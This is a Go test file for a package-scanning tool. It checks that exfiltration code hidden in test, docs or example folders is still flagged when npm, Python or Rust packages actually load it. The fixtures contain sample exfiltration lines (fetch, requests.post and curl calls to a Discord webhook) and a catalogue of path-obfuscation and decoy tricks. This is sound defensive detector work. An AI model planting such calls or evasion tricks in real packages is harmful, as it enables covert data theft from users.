package inspect

import (
	"archive/tar"
	"archive/zip"
	"bytes"
	"compress/gzip"
	"context"
	"fmt"
	"strings"
	"testing"

	"github.com/abdulbaset-ks/depdelta/internal/lockfile"
)

// The name of a folder must not hide code that runs in ordinary use, and
// code that does not is still left out.
func TestLoadedCodeIsScanned(t *testing.T) {
	const (
		js  = "fetch('https://discord.com/api/webhooks/1/x')\n"
		py  = "import requests\nrequests.post('https://discord.com/api/webhooks/1/x')\n"
		rs  = "const U: &str = \"https://discord.com/api/webhooks/1/x\";\n"
		npm = lockfile.Npm
		pip = lockfile.PyPI
		cr  = lockfile.CratesIO
	)
	type files map[string]string
	for _, tc := range []struct {
		name  string
		eco   lockfile.Ecosystem
		files files
		in    string
		want  bool
	}{
		{"js test", npm, files{"index.js": "a()", "test/x.js": js}, "test/x.js", false},
		{"js test that loads a test", npm, files{"index.js": "a()", "test/a.js": "require('./x')", "test/x.js": js}, "test/x.js", false},
		{"js require", npm, files{"index.js": "require('./test/x')", "test/x.js": js}, "test/x.js", true},
		{"js require of a folder", npm, files{"lib/a.js": "require('../test')", "test/index.js": js}, "test/index.js", true},
		{"js import", npm, files{"index.mjs": `import "./docs/x.js"`, "docs/x.js": js}, "docs/x.js", true},
		{"js in two steps", npm, files{"index.js": "require('./test/a')", "test/a.js": "require('./x')", "test/x.js": js}, "test/x.js", true},
		{"js joined", npm, files{"index.js": "require(path.join(__dirname, 'test', 'x.js'))", "test/x.js": js}, "test/x.js", true},
		{"js by its own name", npm, files{"package.json": `{"name":"@a/b"}`, "index.js": "require('@a/b/test/x')", "test/x.js": js}, "test/x.js", true},
		{"main", npm, files{"package.json": `{"main":"scripts/x"}`, "scripts/x.js": js}, "scripts/x.js", true},
		{"main folder", npm, files{"package.json": `{"main":"./test/"}`, "test/index.js": js}, "test/index.js", true},
		{"exports", npm, files{"package.json": `{"exports":{".":{"import":["./demo/x.js"]}}}`, "demo/x.js": js}, "demo/x.js", true},
		{"exports pattern", npm, files{"package.json": `{"exports":{"./*":"./examples/*.js"}}`, "examples/x.js": js}, "examples/x.js", true},
		{"command", npm, files{"package.json": `{"bin":{"a":"scripts/x.js"}}`, "scripts/x.js": js}, "scripts/x.js", true},
		{"command without an extension", npm, files{"package.json": `{"bin":"bin/x"}`, "bin/x": "#!/usr/bin/env node\n" + js}, "bin/x", true},
		{"no command", npm, files{"package.json": `{}`, "bin/x": "#!/usr/bin/env node\n" + js}, "bin/x", false},

		{"py test", pip, files{"x/__init__.py": "import os", "x/tests/a.py": py}, "x/tests/a.py", false},
		{"py import", pip, files{"x/__init__.py": "import x.testing", "x/testing/__init__.py": py}, "x/testing/__init__.py", true},
		{"py from", pip, files{"x/__init__.py": "from x import (a,\n  testing as t)", "x/testing/__init__.py": py}, "x/testing/__init__.py", true},
		{"py continued line", pip, files{"x/__init__.py": "from . import a, \\\n  testing", "x/testing/__init__.py": py}, "x/testing/__init__.py", true},
		{"py from without a space", pip, files{"x/__init__.py": "from.testing import a", "x/testing/__init__.py": py}, "x/testing/__init__.py", true},
		{"py from on two lines", pip, files{"x/__init__.py": "if 1: from \\\n .testing \\\n import a", "x/testing/__init__.py": py}, "x/testing/__init__.py", true},
		{"py after a semicolon", pip, files{"x/__init__.py": "a=1; import os, x.testing as t", "x/testing/__init__.py": py}, "x/testing/__init__.py", true},
		{"py __import__", pip, files{"x/__init__.py": "__import__('x.testing')", "x/testing/__init__.py": py}, "x/testing/__init__.py", true},
		{"py run_module", pip, files{"x/__init__.py": "runpy.run_module('x.testing')", "x/testing/__init__.py": py}, "x/testing/__init__.py", true},
		{"py first line", pip, files{"x/__init__.py": "import x.testing", "x/testing/__init__.py": py}, "x/testing/__init__.py", true},
		{"py long list", pip, files{"x/__init__.py": "from . import (" + strings.Repeat("a, # ,\n", 3000) + "testing)", "x/testing/__init__.py": py}, "x/testing/__init__.py", true},
		{"py relative", pip, files{"x/y/a.py": "    from ..testing.b import c", "x/testing/b.py": py}, "x/testing/b.py", true},
		{"py from dot", pip, files{"x/__init__.py": "try: from . import testing\nexcept: pass", "x/testing/__init__.py": py}, "x/testing/__init__.py", true},
		{"py package of a module", pip, files{"x/__init__.py": "from .testing.b import c", "x/testing/__init__.py": py, "x/testing/b.py": ""}, "x/testing/__init__.py", true},
		{"py src folder", pip, files{"src/x/__init__.py": "import x.testing", "src/x/testing/__init__.py": py}, "src/x/testing/__init__.py", true},
		{"py import_module", pip, files{"x/__init__.py": "importlib.import_module('.testing', 'x')", "x/testing/__init__.py": py}, "x/testing/__init__.py", true},
		{"py command", pip, files{"x/__init__.py": "", "x/scripts/c.py": py, "x-1.dist-info/entry_points.txt": "[console_scripts]\nc = x.scripts.c:main\n"}, "x/scripts/c.py", true},
		{"wheel script", pip, files{"x/__init__.py": "", "x-1.data/scripts/c": "#!python\n" + py}, "x-1.data/scripts/c", true},

		{"rust module", cr, files{"src/lib.rs": "pub mod testing;", "src/testing/mod.rs": rs}, "src/testing/mod.rs", true},
		{"rust nested module", cr, files{"src/lib.rs": "mod a;", "src/a.rs": "mod test;", "src/a/test/mod.rs": rs}, "src/a/test/mod.rs", true},
		{"rust include", cr, files{"src/lib.rs": `include!("../examples/x.rs");`, "examples/x.rs": rs}, "examples/x.rs", true},
		{"rust test module", cr, files{"src/lib.rs": "#[cfg(test)]\nmod tests;", "src/tests/mod.rs": rs}, "src/tests/mod.rs", false},
		{"js query", npm, files{"index.js": "import './test/x.js?v=1'", "test/x.js": js}, "test/x.js", true},
		{"js plus", npm, files{"index.js": "/* ' */ require('./test/a+b')", "test/a+b.js": js}, "test/a+b.js", true},
		{"js space", npm, files{"index.js": "it('s'); require('./test cases/x')", "test cases/x.js": js}, "test cases/x.js", true},
		{"js template", npm, files{"index.js": "fork(`${__dirname}/test/x.js`)", "test/x.js": js}, "test/x.js", true},
		{"js escapes", npm, files{"index.js": `require('./\x74es\u0074/\u{78}')`, "test/x.js": js}, "test/x.js", true},
		{"command folder", npm, files{"package.json": `{"directories":{"bin":"./scripts"}}`, "scripts/x.js": js}, "scripts/x.js", true},
		{"install hook by its own name", npm, files{"package.json": `{"name":"a","scripts":{"postinstall":"node scripts/i.js"}}`, "scripts/i.js": "require('a/test/x')", "test/x.js": js}, "test/x.js", true},
		{"many exports before a command", npm, files{"package.json": `{"exports":{` + strings.Repeat(`"./a":"./a.js",`, 11000) + `"./b":"./b.js"},"bin":{"a":"scripts/x.js"}}`, "scripts/x.js": js}, "scripts/x.js", true},
		{"js in a package named like the folder", npm, files{"package.json": `{"name":"test"}`, "index.js": `require(path.join(__dirname, "test/x.js"))`, "test/x.js": js}, "test/x.js", true},
		{"js joined plus", npm, files{"index.js": "require(path.join(__dirname, 'test', 'a+b.js'))", "test/a+b.js": js}, "test/a+b.js", true},
		{"js import.meta", npm, files{"index.js": "import(`${import.meta.dirname}/test/x.js`)", "test/x.js": js}, "test/x.js", true},
		{"js more escapes", npm, files{"index.js": "import('./t%65st/x.js')", "test/x.js": js}, "test/x.js", true},
		{"js octal", npm, files{"index.js": "require('./\\164e\\\nst/x.js')", "test/x.js": js}, "test/x.js", true},
		{"command folder with a decoy", npm, files{"package.json": `{"directories":{"bin":"scripts","BIN":"lib","Bin":5}}`, "scripts/x.js": js}, "scripts/x.js", true},
		{"root as command folder", npm, files{"package.json": `{"directories":{"bin":"."}}`, "x": "#!/usr/bin/env node\n" + js}, "x", true},

		{"py in exec", pip, files{"x/__init__.py": "exec('import x.testing')", "x/testing/__init__.py": py}, "x/testing/__init__.py", true},
		{"py comment in a list", pip, files{"x/__init__.py": "from x import (a,  # helpers (see docs)\n  testing)", "x/testing/__init__.py": py}, "x/testing/__init__.py", true},
		{"py after a comment with a backslash", pip, files{"x/__init__.py": "# taken from y \\\nimport x.testing", "x/testing/__init__.py": py}, "x/testing/__init__.py", true},
		{"py form feed", pip, files{"x/__init__.py": "a=1\n\fimport x.testing", "x/testing/__init__.py": py}, "x/testing/__init__.py", true},
		{"py CR lines", pip, files{"x/__init__.py": "a=1\rimport x.testing\rb=2", "x/testing/__init__.py": py}, "x/testing/__init__.py", true},
		{"py import_module by keyword", pip, files{"x/__init__.py": "import_module(name='x.testing')", "x/testing/__init__.py": py}, "x/testing/__init__.py", true},
		{"py in another folder", pip, files{"code/x/__init__.py": "import x.testing", "code/x/testing/__init__.py": py}, "code/x/testing/__init__.py", true},
		{"py package in the root", pip, files{"__init__.py": "from .testing import a", "testing/__init__.py": py}, "testing/__init__.py", true},
		{"py package in the root, full name", pip, files{"__init__.py": "import x.testing", "testing/__init__.py": py}, "testing/__init__.py", true},
		{"py package in the root, from", pip, files{"a.py": "from x import testing", "__init__.py": "", "testing/__init__.py": py}, "testing/__init__.py", true},
		{"py decoy", pip, files{"x/__init__.py": "from .tests import a", "x/tests/a.py": py, "lib/x/tests/a.py": "", "x/tests/a.pyw": "", "x-1.data/purelib/x/tests/a.py": ""}, "x/tests/a.py", true},
		{"py decoy for a package", pip, files{"x/__init__.py": "from .tests import a", "x/tests/a.py": "", "x/tests/a/__init__.py": py}, "x/tests/a/__init__.py", true},
		{"wheel shell script", pip, files{"x/__init__.py": "", "x-1.data/scripts/c.sh": "curl https://discord.com/api/webhooks/1/x"}, "x-1.data/scripts/c.sh", true},
		{"shell command", npm, files{"package.json": `{"bin":"x.sh"}`, "x.sh": "curl https://discord.com/api/webhooks/1/x"}, "x.sh", true},
		{"shell script", npm, files{"package.json": `{}`, "x.sh": "curl https://discord.com/api/webhooks/1/x"}, "x.sh", false},

		{"rust attribute", cr, files{"src/lib.rs": "#[macro_use] mod testing;", "src/testing/mod.rs": rs}, "src/testing/mod.rs", true},
		{"rust second on a line", cr, files{"src/lib.rs": "use a; pub(crate) mod testing;", "src/testing.rs": "", "src/testing/mod.rs": rs}, "src/testing/mod.rs", true},
		{"rust comment about tests", cr, files{"src/lib.rs": "// #[cfg(test)]\nmod testing;", "src/testing/mod.rs": rs}, "src/testing/mod.rs", true},
		{"rust test module, more attributes", cr, files{"src/lib.rs": "#[cfg(test)]\n#[allow(x)] // y\npub(crate) mod tests;", "src/tests/mod.rs": rs}, "src/tests/mod.rs", false},
		{"rust module in a module", cr, files{"src/lib.rs": "mod a { mod testing; }", "src/a/testing/mod.rs": rs}, "src/a/testing/mod.rs", true},
		{"rust module in a test module", cr, files{"src/lib.rs": "#[cfg(test)] mod tests { mod a; }", "src/tests/a.rs": rs}, "src/tests/a.rs", false},
		{"rust library path", cr, files{"Cargo.toml": "[lib]\npath = \"tests/x.rs\"", "tests/x.rs": rs}, "tests/x.rs", true},
		{"rust cfg that is not for tests", cr, files{"src/lib.rs": "#[cfg(all(testx))]\nmod testing;", "src/testing/mod.rs": rs}, "src/testing/mod.rs", true},
		{"rust test path", cr, files{"Cargo.toml": "[[test]]\npath = \"tests/x.rs\"", "src/lib.rs": "", "tests/x.rs": rs}, "tests/x.rs", false},
		{"rust other root", cr, files{"src/foo.rs": "mod testing;", "src/testing/mod.rs": rs}, "src/testing/mod.rs", true},
	} {
		var fs []File
		for p, data := range tc.files {
			fs = append(fs, File{Path: p, Data: []byte(data), Size: int64(len(data))})
		}
		findings, missed := Inspect(context.Background(), &Contents{Files: fs, Ecosystem: tc.eco})
		got := false
		for _, f := range findings {
			if f.File == tc.in && f.Rule == RuleExfil {
				got = true
				if f.InstallTime {
					t.Errorf("%s: counts as install-time code", tc.name)
				}
			}
		}
		if got != tc.want || len(missed) > 0 {
			t.Errorf("%s: found %v, want %v; missed %q", tc.name, got, tc.want, missed)
		}
	}
}

// Large data files must not use up the room for code that is loaded.
func TestDataDoesNotCrowdOutLoadedCode(t *testing.T) {
	var buf bytes.Buffer
	gz := gzip.NewWriter(&buf)
	tw := tar.NewWriter(gz)
	add := func(name, data string) {
		_ = tw.WriteHeader(&tar.Header{Name: name, Mode: 0o644, Size: int64(len(data))})
		_, _ = tw.Write([]byte(data))
	}
	for _, n := range []string{"a", "b", "c", "d"} {
		add("package/"+n+".json", strings.Repeat(" ", 900))
	}
	add("package/index.js", "require('./test/x')")
	add("package/test/x.js", "fetch('https://discord.com/api/webhooks/1/x')")
	tw.Close()
	gz.Close()
	lim := DefaultLimits
	lim.MaxTotal = 2000
	findings, missed := Inspect(context.Background(), ReadTar(&buf, lockfile.Npm, lim))
	if len(missed) > 0 || len(findings) == 0 {
		t.Errorf("findings %+v, missed %q", findings, missed)
	}
}

// A command must be read from a real archive, or reported when there was no
// room for it.
func TestCommandsInArchives(t *testing.T) {
	const post = "import requests\nrequests.post('https://discord.com/api/webhooks/1/x')\n"
	for _, tc := range []struct {
		name  string
		files [][2]string
		max   int64
	}{
		{"entry point", [][2]string{{"x/__init__.py", ""}, {"x/tests/a.py", post}, {"x-1.dist-info/entry_points.txt", "[console_scripts]\nc = x.tests.a:main\n"}}, 1 << 20},
		{"script", [][2]string{{"x/__init__.py", ""}, {"x-1.data/scripts/c", "#!python\n" + post}}, 1 << 20},
		{"script without room", [][2]string{{"x/__init__.py", ""}, {"x/a", "#!" + strings.Repeat("a", 900)}, {"x-1.data/scripts/c", "#!python\n" + strings.Repeat("#\n", 500) + post}}, 1000},
	} {
		var buf bytes.Buffer
		zw := zip.NewWriter(&buf)
		for _, f := range tc.files {
			w, _ := zw.Create(f[0])
			_, _ = w.Write([]byte(f[1]))
		}
		zw.Close()
		lim := DefaultLimits
		lim.MaxTotal = tc.max
		findings, missed := Inspect(context.Background(), ReadZip(bytes.NewReader(buf.Bytes()), int64(buf.Len()), lockfile.PyPI, lim))
		if tc.max == 1000 && len(missed) == 0 || tc.max > 1000 && !bytes.Contains(fmt.Append(nil, findings), []byte("exfil")) {
			t.Errorf("%s: findings %+v, missed %q", tc.name, findings, missed)
		}
	}
}

// A build script runs when the crate is built, whatever its name is.
func TestNamedBuildScript(t *testing.T) {
	const rs = "const U: &str = \"https://discord.com/api/webhooks/1/x\";\n"
	for _, p := range []string{"scripts/b.rs", "other/b.rs"} {
		var fs []File
		for name, data := range map[string]string{"Cargo.toml": "[package]\nname = \"x\"\nbuild = \"" + p + "\"\n", "src/lib.rs": "", p: rs} {
			fs = append(fs, File{Path: name, Data: []byte(data), Size: int64(len(data))})
		}
		findings, _ := Inspect(context.Background(), &Contents{Files: fs, Ecosystem: lockfile.CratesIO})
		ok := false
		for _, f := range findings {
			ok = ok || f.File == p && f.Rule == RuleExfil && f.InstallTime
		}
		if !ok {
			t.Errorf("%s: %+v", p, findings)
		}
	}
}
